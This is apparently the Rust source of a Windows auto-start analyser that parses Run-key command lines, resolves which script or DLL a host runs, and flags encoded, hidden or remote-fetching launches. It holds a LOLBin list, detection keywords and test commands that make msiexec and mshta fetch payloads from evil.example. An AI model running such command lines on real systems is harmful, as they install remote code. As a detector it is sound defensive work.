//! Parsing of auto-start command lines into what actually runs.
//!
//! A Run value like `wscript.exe "C:\x\evil.vbs"` launches Microsoft's signed `wscript.exe`,
//! but the code that matters is the script. [`parse`] therefore reports both the launcher
//! (`exe`) and the thing it executes (`target`), plus suspicious command-line features.
//!
//! The filesystem and environment are injected so the logic is testable without a machine.

/// What a command line launches.
#[derive(Debug, Clone, PartialEq, Eq, Default)]
pub struct Launch {
    /// The launched executable. `None` for script files that Windows opens by association.
    pub exe: Option<String>,
    pub args: String,
    /// The script or DLL a host executes, when one could be determined.
    pub target: Option<String>,
    /// Lowercase launcher name (e.g. `wscript.exe`) when the entry goes through a host.
    pub host: Option<String>,
    /// Human-readable suspicious features of the command line.
    pub flags: Vec<String>,
}

pub type EnvLookup<'a> = &'a dyn Fn(&str) -> Option<String>;
pub type FileExists<'a> = &'a dyn Fn(&str) -> bool;

const FLAG_ENCODED: &str = "encoded PowerShell command";
const FLAG_HIDDEN: &str = "hidden window";
const FLAG_BYPASS: &str = "execution policy bypass";
const FLAG_REMOTE: &str = "downloads or runs remote content";
const FLAG_INLINE: &str = "inline script code";

const MAX_NESTING: usize = 2;

/// Microsoft-signed binaries that can download or execute arbitrary content (LOLBins).
const RUNS_OTHER_CODE: &[&str] = &[
    "msiexec.exe",
    "forfiles.exe",
    "certutil.exe",
    "bitsadmin.exe",
    "control.exe",
    "msbuild.exe",
    "installutil.exe",
    "regasm.exe",
    "regsvcs.exe",
    "mavinject.exe",
    "pcalua.exe",
    "wmic.exe",
    "cmstp.exe",
];

/// Replaces `%NAME%` references using `var`; unknown names are left as written.
pub fn expand_env(input: &str, var: EnvLookup<'_>) -> String {
    let mut out = String::with_capacity(input.len());
    let mut rest = input;
    while let Some(start) = rest.find('%') {
        out.push_str(&rest[..start]);
        let after = &rest[start + 1..];
        match after.find('%') {
            Some(end) if end > 0 => match var(&after[..end]) {
                Some(value) => {
                    out.push_str(&value);
                    rest = &after[end + 1..];
                }
                None => {
                    out.push('%');
                    rest = after;
                }
            },
            _ => {
                out.push('%');
                rest = after;
            }
        }
    }
    out.push_str(rest);
    out
}

fn is_separator(c: char) -> bool {
    c == '\\' || c == '/'
}

fn file_name(path: &str) -> &str {
    path.rsplit(is_separator).next().unwrap_or(path)
}

fn extension(name: &str) -> Option<&str> {
    name.rsplit_once('.').map(|(_, ext)| ext)
}

/// Splits a command line into quote-aware tokens (quotes removed).
fn tokenize(args: &str) -> Vec<String> {
    let mut tokens = Vec::new();
    let mut current = String::new();
    let mut in_quotes = false;
    let mut started = false;
    for c in args.chars() {
        match c {
            '"' => {
                in_quotes = !in_quotes;
                started = true;
            }
            c if c.is_whitespace() && !in_quotes => {
                if started {
                    tokens.push(std::mem::take(&mut current));
                    started = false;
                }
            }
            c => {
                current.push(c);
                started = true;
            }
        }
    }
    if started {
        tokens.push(current);
    }
    tokens
}

/// `cand` as-is if it exists, else with `.exe` appended (CreateProcess behaviour).
fn existing(cand: &str, exists: FileExists<'_>) -> Option<String> {
    if exists(cand) {
        return Some(cand.to_owned());
    }
    if extension(file_name(cand)).is_none() {
        let with_exe = format!("{cand}.exe");
        if exists(&with_exe) {
            return Some(with_exe);
        }
    }
    None
}

/// Separates the executable from its arguments the way CreateProcess does: quoted paths end at
/// the closing quote; unquoted ones are probed one whitespace-delimited prefix at a time.
fn split_command(command: &str, exists: FileExists<'_>) -> (String, String) {
    let command = command.trim();
    if let Some(rest) = command.strip_prefix('"') {
        return match rest.find('"') {
            Some(end) => (rest[..end].to_owned(), rest[end + 1..].trim().to_owned()),
            None => (rest.to_owned(), String::new()),
        };
    }

    let mut ends: Vec<usize> = command.match_indices(char::is_whitespace).map(|(i, _)| i).collect();
    ends.push(command.len());
    for &end in &ends {
        let cand = &command[..end];
        if cand.is_empty() {
            continue;
        }
        if let Some(found) = existing(cand, exists) {
            return (found, command[end..].trim().to_owned());
        }
    }
    let first = ends[0];
    (command[..first].to_owned(), command[first..].trim().to_owned())
}

/// Finds a bare file name (`rundll32.exe`) in System32, the Windows directory, then `PATH`.
fn resolve_bare(name: &str, var: EnvLookup<'_>, exists: FileExists<'_>) -> String {
    if name.contains(is_separator) {
        return name.to_owned();
    }
    let root = var("SystemRoot").unwrap_or_else(|| "C:\\Windows".to_owned());
    let mut dirs = vec![format!("{root}\\System32"), root];
    if let Some(path) = var("PATH") {
        dirs.extend(path.split(';').filter(|d| !d.is_empty()).map(str::to_owned));
    }
    for dir in dirs {
        if let Some(found) = existing(&format!("{}\\{name}", dir.trim_end_matches('\\')), exists) {
            return found;
        }
    }
    name.to_owned()
}

/// Launcher used by Windows for a script extension opened via file association.
fn host_for_extension(ext: &str) -> Option<&'static str> {
    match ext {
        "vbs" | "vbe" | "js" | "jse" | "wsf" | "wsh" => Some("wscript.exe"),
        "bat" | "cmd" => Some("cmd.exe"),
        "ps1" => Some("powershell.exe"),
        "hta" => Some("mshta.exe"),
        _ => None,
    }
}

fn push_flag(flags: &mut Vec<String>, flag: &str) {
    if !flags.iter().any(|f| f == flag) {
        flags.push(flag.to_owned());
    }
}

fn is_remote_or_inline(arg: &str) -> bool {
    let lower = arg.to_lowercase();
    lower.starts_with("http://")
        || lower.starts_with("https://")
        || lower.starts_with("vbscript:")
        || lower.starts_with("javascript:")
}

fn contains_remote(args: &str) -> bool {
    let lower = args.to_lowercase();
    lower.contains("http://") || lower.contains("https://")
}

fn powershell_flags(tokens: &[String], flags: &mut Vec<String>) {
    let lowered: Vec<String> = tokens.iter().map(|t| t.to_lowercase()).collect();
    for (i, tok) in lowered.iter().enumerate() {
        let Some(name) = tok.strip_prefix('-').or_else(|| tok.strip_prefix('/')) else { continue };
        let next = lowered.get(i + 1).map(String::as_str).unwrap_or("");
        // PowerShell accepts any unambiguous prefix of a parameter name, plus the documented
        // aliases `-ec` (EncodedCommand) and `-ep` (ExecutionPolicy).
        if !name.is_empty() && ("encodedcommand".starts_with(name) || name == "ec") {
            push_flag(flags, FLAG_ENCODED);
        } else if !name.is_empty() && "windowstyle".starts_with(name) && matches!(next, "hidden" | "h" | "hid") {
            push_flag(flags, FLAG_HIDDEN);
        } else if (name == "ep" || (name.len() >= 2 && "executionpolicy".starts_with(name))) && next == "bypass" {
            push_flag(flags, FLAG_BYPASS);
        } else if matches!(name, "command" | "c") || name.starts_with("comm") {
            push_flag(flags, FLAG_INLINE);
        }
    }
    let joined = lowered.join(" ");
    if joined.contains("downloadstring")
        || joined.contains("downloadfile")
        || joined.contains("invoke-webrequest")
        || joined.contains("iwr ")
    {
        push_flag(flags, FLAG_REMOTE);
    }
    if joined.contains("iex") || joined.contains("invoke-expression") {
        push_flag(flags, FLAG_INLINE);
    }
}

/// Parses a registered command line. `var` looks up environment variables (case-insensitive);
/// `exists` reports whether a file exists.
pub fn parse(command: &str, var: EnvLookup<'_>, exists: FileExists<'_>) -> Launch {
    parse_nested(command, var, exists, 0)
}

fn parse_nested(command: &str, var: EnvLookup<'_>, exists: FileExists<'_>, depth: usize) -> Launch {
    let expanded = expand_env(command, var);
    let (exe_raw, args) = split_command(&expanded, exists);
    if exe_raw.is_empty() {
        return Launch { args, ..Launch::default() };
    }
    let exe_path = resolve_bare(&exe_raw, var, exists);
    let name = file_name(&exe_path).to_lowercase();

    // A script file registered directly is opened through its associated host.
    if let Some(host) = extension(&name).and_then(host_for_extension) {
        let mut flags = Vec::new();
        if contains_remote(&args) {
            push_flag(&mut flags, FLAG_REMOTE);
        }
        return Launch { exe: None, args, target: Some(exe_path), host: Some(host.to_owned()), flags };
    }

    let tokens = tokenize(&args);
    let mut launch = Launch { exe: Some(exe_path), args: args.clone(), ..Launch::default() };

    match name.as_str() {
        "wscript.exe" | "cscript.exe" => {
            launch.host = Some(name);
            launch.target = tokens.iter().find(|t| !t.starts_with('/')).cloned();
        }
        "mshta.exe" => {
            launch.host = Some(name);
            match tokens.iter().find(|t| !t.starts_with('/')) {
                Some(t) if is_remote_or_inline(t) => {
                    push_flag(&mut launch.flags, FLAG_REMOTE);
                    push_flag(&mut launch.flags, FLAG_INLINE);
                }
                Some(t) => launch.target = Some(t.clone()),
                None => {}
            }
        }
        "rundll32.exe" => {
            launch.host = Some(name);
            // rundll32 accepts option switches (/d, /s, ...) before the DLL,Entry argument.
            if let Some(first) = tokens.iter().find(|t| !t.starts_with('/')) {
                let dll = first.rsplit_once(',').map_or(first.as_str(), |(left, _)| left);
                launch.target = Some(resolve_bare(dll.trim(), var, exists));
            }
        }
        "regsvr32.exe" => {
            launch.host = Some(name);
            launch.target = tokens.iter().rev().find(|t| !t.starts_with('/') && !t.starts_with('-')).cloned();
            if tokens.iter().any(|t| is_remote_or_inline(t.trim_start_matches("/i:").trim_start_matches("/I:"))) {
                push_flag(&mut launch.flags, FLAG_REMOTE);
            }
        }
        "cmd.exe" => {
            launch.host = Some(name);
            if let Some(idx) = find_cmd_switch(&args) {
                let inner = strip_start_prefix(args[idx + 2..].trim().trim_matches('"').trim());
                if depth < MAX_NESTING && !inner.is_empty() {
                    let nested = parse_nested(inner, var, exists, depth + 1);
                    launch.target = nested.target.or(nested.exe);
                    for flag in nested.flags {
                        push_flag(&mut launch.flags, &flag);
                    }
                }
            }
        }
        "powershell.exe" | "pwsh.exe" => {
            launch.host = Some(name);
            powershell_flags(&tokens, &mut launch.flags);
            let file_idx = tokens.iter().position(|t| {
                let l = t.to_lowercase();
                matches!(l.as_str(), "-file" | "-f" | "/file")
            });
            launch.target = file_idx.and_then(|i| tokens.get(i + 1)).cloned();
        }
        // Signed Windows tools that can fetch or run arbitrary code; treated as hosts so they
        // are never trusted just for being Microsoft-signed.
        other if RUNS_OTHER_CODE.contains(&other) => launch.host = Some(name),
        _ => {}
    }

    // Any entry that pulls remote content is notable, whatever launches it.
    if contains_remote(&args) {
        push_flag(&mut launch.flags, FLAG_REMOTE);
    }
    launch
}

/// Byte offset of a `/c`, `/k` or `/r` switch in cmd.exe arguments, matched only where it
/// starts a token so a path like `C:\tools\abc` isn't mistaken for one.
///
/// Scans the original bytes: offsets taken from a lowercased copy can differ from the
/// original's (some characters change length when lowercased) and would panic when sliced.
fn find_cmd_switch(args: &str) -> Option<usize> {
    let bytes = args.as_bytes();
    (0..bytes.len().saturating_sub(1)).find(|&i| {
        bytes[i] == b'/'
            && matches!(bytes[i + 1], b'c' | b'C' | b'k' | b'K' | b'r' | b'R')
            && (i == 0 || bytes[i - 1].is_ascii_whitespace())
    })
}

/// `start /min "" evil.exe` runs `evil.exe`; drops the `start`, its `/option` switches and an
/// optional quoted window title.
fn strip_start_prefix(inner: &str) -> &str {
    let trimmed = inner.trim_start();
    // `get` returns None if byte 5 isn't a char boundary, which also means it isn't "start".
    let Some(word) = trimmed.get(..5) else { return inner };
    if !word.eq_ignore_ascii_case("start") || !trimmed[5..].starts_with(char::is_whitespace) {
        return inner;
    }
    let mut rest = trimmed[5..].trim_start();
    while rest.starts_with('/') {
        rest = rest.split_once(char::is_whitespace).map_or("", |(_, tail)| tail).trim_start();
    }
    // A leading quoted token with no path separator is the window title, not the program.
    if let Some(after_quote) = rest.strip_prefix('"')
        && let Some(end) = after_quote.find('"')
        && !after_quote[..end].contains(is_separator)
    {
        return after_quote[end + 1..].trim_start();
    }
    rest
}

#[cfg(test)]
mod tests {
    use super::*;
    use std::collections::{HashMap, HashSet};

    fn env() -> HashMap<String, String> {
        HashMap::from([
            ("systemroot".to_owned(), "C:\\WINDOWS".to_owned()),
            ("windir".to_owned(), "C:\\WINDOWS".to_owned()),
            ("appdata".to_owned(), "C:\\Users\\bob\\AppData\\Roaming".to_owned()),
            ("path".to_owned(), "C:\\Tools;C:\\WINDOWS".to_owned()),
        ])
    }

    fn files(list: &[&str]) -> HashSet<String> {
        list.iter().map(|s| s.to_lowercase()).collect()
    }

    fn run(command: &str, existing_files: &[&str]) -> Launch {
        let env = env();
        let existing = files(existing_files);
        parse(
            command,
            &|name| env.get(&name.to_lowercase()).cloned(),
            &|path| existing.contains(&path.to_lowercase()),
        )
    }

    #[test]
    fn expands_known_variables_and_keeps_unknown_ones() {
        let env = env();
        let out = expand_env("%APPDATA%\\x\\%NOPE%\\a%", &|n| env.get(&n.to_lowercase()).cloned());
        assert_eq!(out, "C:\\Users\\bob\\AppData\\Roaming\\x\\%NOPE%\\a%");
    }

    #[test]
    fn quoted_path_with_arguments() {
        let l = run("\"C:\\Program Files\\SteelSeries\\GG\\gg.exe\" -dataPath=\"C:\\ProgramData\\SteelSeries\\GG\" -auto=true", &[]);
        assert_eq!(l.exe.as_deref(), Some("C:\\Program Files\\SteelSeries\\GG\\gg.exe"));
        assert_eq!(l.args, "-dataPath=\"C:\\ProgramData\\SteelSeries\\GG\" -auto=true");
        assert!(l.host.is_none() && l.target.is_none());
    }

    #[test]
    fn unquoted_path_with_spaces_is_probed() {
        let l = run(
            "C:\\Program Files\\Cloudflare\\Cloudflare WARP\\Cloudflare WARP.exe --minimized",
            &["C:\\Program Files\\Cloudflare\\Cloudflare WARP\\Cloudflare WARP.exe"],
        );
        assert_eq!(l.exe.as_deref(), Some("C:\\Program Files\\Cloudflare\\Cloudflare WARP\\Cloudflare WARP.exe"));
        assert_eq!(l.args, "--minimized");
    }

    #[test]
    fn unquoted_path_without_extension_gets_exe_appended() {
        let l = run("C:\\Tools\\thing /x", &["C:\\Tools\\thing.exe"]);
        assert_eq!(l.exe.as_deref(), Some("C:\\Tools\\thing.exe"));
    }

    #[test]
    fn unquoted_missing_file_falls_back_to_first_token() {
        let l = run("C:\\Gone\\app.exe -x", &[]);
        assert_eq!(l.exe.as_deref(), Some("C:\\Gone\\app.exe"));
        assert_eq!(l.args, "-x");
    }

    #[test]
    fn environment_variables_expand_in_the_path() {
        let l = run("%APPDATA%\\Thing\\thing.exe --minimized", &[]);
        assert_eq!(l.exe.as_deref(), Some("C:\\Users\\bob\\AppData\\Roaming\\Thing\\thing.exe"));
    }

    #[test]
    fn bare_name_resolves_through_system32() {
        let l = run("rundll32.exe shell32.dll,Control_RunDLL", &["C:\\WINDOWS\\System32\\rundll32.exe", "C:\\WINDOWS\\System32\\shell32.dll"]);
        assert_eq!(l.exe.as_deref(), Some("C:\\WINDOWS\\System32\\rundll32.exe"));
        assert_eq!(l.host.as_deref(), Some("rundll32.exe"));
        assert_eq!(l.target.as_deref(), Some("C:\\WINDOWS\\System32\\shell32.dll"));
    }

    #[test]
    fn rundll32_option_switches_are_skipped() {
        let l = run(
            "%windir%\\system32\\rundll32.exe /d acproxy.dll,PerformAutochkOperations",
            &["C:\\WINDOWS\\System32\\rundll32.exe", "C:\\WINDOWS\\System32\\acproxy.dll"],
        );
        assert_eq!(l.target.as_deref(), Some("C:\\WINDOWS\\System32\\acproxy.dll"));
    }

    #[test]
    fn script_registered_directly_runs_through_its_host() {
        // Real entry shape from a Run key: the value is just a quoted .vbs path.
        let l = run("\"C:\\Users\\bob\\AppData\\Roaming\\Hub\\collector.vbs\"", &[]);
        assert_eq!(l.exe, None);
        assert_eq!(l.target.as_deref(), Some("C:\\Users\\bob\\AppData\\Roaming\\Hub\\collector.vbs"));
        assert_eq!(l.host.as_deref(), Some("wscript.exe"));
    }

    #[test]
    fn wscript_target_skips_option_switches() {
        let l = run("wscript.exe //B //Nologo \"C:\\x\\a.vbs\" arg", &["C:\\WINDOWS\\System32\\wscript.exe"]);
        assert_eq!(l.host.as_deref(), Some("wscript.exe"));
        assert_eq!(l.target.as_deref(), Some("C:\\x\\a.vbs"));
    }

    #[test]
    fn rundll32_with_quoted_dll_and_entry_point() {
        let l = run("\"C:\\WINDOWS\\system32\\rundll32.exe\" \"C:\\Users\\bob\\AppData\\Local\\evil.dll\",Start", &[]);
        assert_eq!(l.target.as_deref(), Some("C:\\Users\\bob\\AppData\\Local\\evil.dll"));
    }

    #[test]
    fn cmd_c_resolves_the_inner_program() {
        let l = run(
            "cmd.exe /c \"C:\\Users\\bob\\run.bat\"",
            &["C:\\WINDOWS\\System32\\cmd.exe"],
        );
        assert_eq!(l.host.as_deref(), Some("cmd.exe"));
        assert_eq!(l.target.as_deref(), Some("C:\\Users\\bob\\run.bat"));
    }

    #[test]
    fn cmd_c_with_powershell_inherits_its_flags() {
        let l = run("cmd /c powershell -w hidden -enc SQBFAFgA", &["C:\\WINDOWS\\System32\\cmd.exe", "C:\\WINDOWS\\System32\\powershell.exe"]);
        assert!(l.flags.contains(&FLAG_ENCODED.to_owned()), "{:?}", l.flags);
        assert!(l.flags.contains(&FLAG_HIDDEN.to_owned()), "{:?}", l.flags);
    }

    #[test]
    fn powershell_flags_are_detected_with_abbreviations() {
        let l = run(
            "powershell.exe -NoP -W Hidden -ExecutionPolicy Bypass -EncodedCommand AAAA",
            &["C:\\WINDOWS\\System32\\powershell.exe"],
        );
        for flag in [FLAG_ENCODED, FLAG_HIDDEN, FLAG_BYPASS] {
            assert!(l.flags.contains(&flag.to_owned()), "missing {flag}: {:?}", l.flags);
        }
        let short = run("powershell -enc AAAA", &["C:\\WINDOWS\\System32\\powershell.exe"]);
        assert!(short.flags.contains(&FLAG_ENCODED.to_owned()));
    }

    #[test]
    fn plain_powershell_file_launch_has_no_flags_and_a_target() {
        let l = run("powershell.exe -File \"C:\\Scripts\\sync.ps1\"", &["C:\\WINDOWS\\System32\\powershell.exe"]);
        assert_eq!(l.target.as_deref(), Some("C:\\Scripts\\sync.ps1"));
        assert!(l.flags.is_empty(), "{:?}", l.flags);
    }

    #[test]
    fn execution_policy_is_not_mistaken_for_encoded_command() {
        let l = run("powershell.exe -ExecutionPolicy RemoteSigned -File x.ps1", &["C:\\WINDOWS\\System32\\powershell.exe"]);
        assert!(!l.flags.contains(&FLAG_ENCODED.to_owned()), "{:?}", l.flags);
        assert!(!l.flags.contains(&FLAG_BYPASS.to_owned()));
    }

    #[test]
    fn cmd_start_with_empty_title_resolves_the_real_program() {
        let l = run(
            "cmd /c start \"\" \"C:\\Users\\bob\\evil.exe\"",
            &["C:\\WINDOWS\\System32\\cmd.exe", "C:\\Users\\bob\\evil.exe"],
        );
        assert_eq!(l.target.as_deref(), Some("C:\\Users\\bob\\evil.exe"));
    }

    #[test]
    fn non_ascii_arguments_never_panic() {
        // 'İ' is 2 bytes but lowercases to 3, which used to shift offsets and panic on slicing.
        for cmd in [
            "cmd.exe /d İİİİ /c x",
            "cmd.exe İİİİİİİİ /c start İİİ",
            "cmd /c ȺȺȺȺ",
            "powershell İİ -ec AAAA",
            "wscript.exe İİİ.vbs",
            "start İİİİ",
            "cmd /c start",
            "cmd /c İ",
        ] {
            let _ = run(cmd, &[]);
        }
    }

    /// Registry values are attacker-controllable and the release build aborts on panic, so the
    /// parser must survive arbitrary text. Deterministic pseudo-random strings built from
    /// characters that exercise quoting, switches, env expansion and case-mapping length changes.
    #[test]
    fn random_hostile_input_never_panics() {
        const PIECES: &[&str] = &[
            "cmd", " ", " /c ", "/k", "start", "\"", "\"\"", "%", "%APPDATA%", "%x", "\\", "/", ",", "-", "-enc",
            "-ec", "powershell", "wscript.exe", "rundll32.exe", "mshta", ".vbs", "İ", "Ⱥ", "K", "ß", "ǅ", "\u{307}",
            "é", "日本", "\u{0}", "\t", "http://", ":", "a", "C:\\Program Files\\", ".exe", "/min", "msiexec",
        ];
        let mut seed: u64 = 0x2545_F491_4F6C_DD1D;
        let mut next = move || {
            seed ^= seed << 13;
            seed ^= seed >> 7;
            seed ^= seed << 17;
            seed
        };
        for _ in 0..30_000 {
            let len = (next() % 14) as usize;
            let cmd: String = (0..len).map(|_| PIECES[(next() % PIECES.len() as u64) as usize]).collect();
            let _ = run(&cmd, &["C:\\WINDOWS\\System32\\cmd.exe", "C:\\WINDOWS\\System32\\powershell.exe"]);
        }
    }

    #[test]
    fn cmd_start_with_options_and_title_resolves_the_program() {
        let files = ["C:\\WINDOWS\\System32\\cmd.exe", "C:\\Users\\bob\\evil.exe"];
        for cmd in [
            "cmd /c start /min \"\" C:\\Users\\bob\\evil.exe",
            "cmd /c Start /B /wait \"title\" \"C:\\Users\\bob\\evil.exe\"",
            "cmd /c START C:\\Users\\bob\\evil.exe",
        ] {
            let l = run(cmd, &files);
            assert_eq!(l.target.as_deref(), Some("C:\\Users\\bob\\evil.exe"), "{cmd}");
        }
    }

    #[test]
    fn cmd_switch_is_not_matched_inside_a_path() {
        // "/c" appears inside the path "C:/tools/abc/..." but is not a switch.
        let l = run("cmd.exe /d C:/tools/abc/run.bat", &["C:\\WINDOWS\\System32\\cmd.exe"]);
        assert_eq!(l.host.as_deref(), Some("cmd.exe"));
        assert!(l.target.is_none(), "{:?}", l.target);
    }

    #[test]
    fn powershell_ec_and_ep_aliases_are_recognised() {
        let l = run("powershell -ec AAAA -ep bypass", &["C:\\WINDOWS\\System32\\powershell.exe"]);
        assert!(l.flags.contains(&FLAG_ENCODED.to_owned()), "{:?}", l.flags);
        assert!(l.flags.contains(&FLAG_BYPASS.to_owned()), "{:?}", l.flags);
    }

    #[test]
    fn msiexec_with_a_url_is_a_host_with_a_remote_flag() {
        let l = run("msiexec.exe /i https://evil.example/x.msi /qn", &["C:\\WINDOWS\\System32\\msiexec.exe"]);
        assert_eq!(l.host.as_deref(), Some("msiexec.exe"));
        assert!(l.flags.contains(&FLAG_REMOTE.to_owned()), "{:?}", l.flags);
    }

    #[test]
    fn plain_programs_with_urls_are_flagged_too() {
        let l = run("\"C:\\Program Files\\App\\app.exe\" --update-url https://example.com", &[]);
        assert!(l.flags.contains(&FLAG_REMOTE.to_owned()));
        assert!(l.host.is_none());
    }

    #[test]
    fn mshta_remote_url_is_flagged() {
        let l = run("mshta.exe https://evil.example/a.hta", &["C:\\WINDOWS\\System32\\mshta.exe"]);
        assert!(l.flags.contains(&FLAG_REMOTE.to_owned()));
        assert!(l.target.is_none());
    }

    #[test]
    fn empty_command_is_harmless() {
        assert_eq!(run("   ", &[]).exe, None);
    }
}
